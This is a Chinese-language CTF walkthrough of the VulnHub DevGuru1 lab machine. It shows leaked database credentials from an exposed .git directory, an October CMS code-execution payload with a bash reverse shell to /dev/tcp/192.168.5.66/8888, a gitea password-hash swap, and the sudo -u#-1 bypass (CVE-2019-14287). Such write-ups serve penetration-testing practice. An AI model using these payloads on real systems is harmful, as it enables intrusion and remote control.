---
title: "VulnHub · DevGuru1"
published: 2024-10-11T13:01:00.000+00:00
description: "发现.git目录，通过githack下载下来，然后发现了数据库账号密码： 'database' = 'octoberdb', 'username' = 'october', 'password' = 'SQ66EBYx4GT3byXH', "
category: "VulnHub"
tags: ["Linux", "Bypass"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透测试

发现.git目录，通过githack下载下来，然后发现了数据库账号密码：

![](./img-04.webp)

'database'   => 'octoberdb',

'username'   => 'october',

'password'   => 'SQ66EBYx4GT3byXH',

![](./img-05.webp)

同时gobuster发现：

adminer页数据库管理工具

![](./img-06.webp)

登录成功：

![](./img-07.webp)

密码hash，但是很可惜，没查到：

![](./img-08.webp)

但是可以添加用户：

然后又是小技巧了，hash id 和hash-identifier认不出来，但是百度是有案例的，直接把前面一截拿到百度搜：

![](./img-09.webp)

![](./img-10.webp)

![](./img-11.webp)

研究了半天这里的漏洞利用，查了资料原来是这里就可以直接修改代码执行：

markup:

{{ this.page.PoisonVar }}

![](./img-12.webp)

code:

function onStart()

{

$this->page["PoisonVar"] = exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.5.66/8888 0>&1'");

}

![](./img-13.webp)

点

![](./img-14.webp)

## 提权

秒了再说：

![](./img-15.webp)

看一下作者留下的提权路径：

![](./img-16.webp)

数据库：

; Database to use. Either "mysql", "postgres", "mssql" or "sqlite3".

DB_TYPE             = mysql

HOST                = 127.0.0.1:3306

NAME                = gitea

USER                = gitea

; Use PASSWD = your password for quoting if you use special characters in the password.

PASSWD              = UfFPTF8C8jjxVF2m

![](./img-17.webp)

这里可以用mysql命令行，也可以用之前的adminer，当然图形化好一点：

![](./img-18.webp)

修改密码为这个：

pbkdf2算法：

123456

4f6289d97c8e4bb7d06390ee09320a272ae31b07363dbee078dea49e4881cdda50f886b52ed5a89578a0e42cca143775d8cb

![](./img-19.webp)

添加反弹shell:

![](./img-20.webp)

随便修改一个文件：

![](./img-21.webp)

就可以拿到

![](./img-22.webp)

sudo 提权：

这里利用了CVE-2019-14287 sudo权限绕过漏洞，在允许使用所有用户，但是仅仅不允许使用root用户的时候可以尝试，加上

-u#-1

![](./img-23.webp)